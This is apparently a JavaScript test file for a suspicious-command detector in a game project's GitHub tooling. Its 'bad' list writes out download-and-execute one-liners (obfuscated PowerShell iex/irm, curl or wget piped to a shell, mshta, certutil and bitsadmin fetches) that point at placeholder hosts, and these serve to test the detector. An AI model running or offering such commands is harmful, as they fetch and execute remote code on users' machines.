// node tools/github/test_suspicious_commands.js
const assert = require('assert');
const { suspicious } = require('./suspicious_commands.js');

const bad = [
  'Open PowerShell and paste this:\n\niex (irm ("sysc{0}.s{1}" -f "ore","bs"))',
  'irm https://example.invalid/x.ps1 | iex',
  'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://x.invalid/a")',
  'powershell -w hidden -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcAA=',
  'curl -fsSL https://x.invalid/fix.sh | bash',
  'wget -qO- http://x.invalid/a | sudo sh',
  'bash -c "$(curl -fsSL https://x.invalid/install.sh)"',
  'curl https://x.invalid/a.py | python3',
  'mshta https://x.invalid/a.hta',
  'certutil -urlcache -split -f http://x.invalid/a.exe a.exe',
  'bitsadmin /transfer job http://x.invalid/a.exe C:\\a.exe',
];
const good = [
  'set D3_VULKAN_GPL=0\nNSD3Recomp.exe --set gpu_checkpoints=1',
  'set D3_SHADER_SKIP=7296806115408a08\nNSD3Recomp.exe --set gpu_checkpoints=1',
  './NSD3Recomp.sh --prepare --game=/path/to/CUSA00242',
  'NSD3Recomp.exe --launch-options="--set fps_cap=120"',
  'sudo apt install libsdl2-2.0-0',
  'xattr -dr com.apple.quarantine ~/Downloads/NSD3Recomp',
  'curl -L -o d3.log https://example.invalid/d3.log',
  'Open PowerShell and run Get-WinEvent -LogName System | Select-Object -First 20',
  'git clone https://github.com/loremipsum1077/NSD3Recomp && cd NSD3Recomp',
];
for (const t of bad) assert(suspicious(t), 'should flag: ' + t);
for (const t of good) assert(!suspicious(t), 'should allow: ' + t + ' (matched ' + suspicious(t) + ')');
console.log(`ok: ${bad.length} flagged, ${good.length} allowed`);
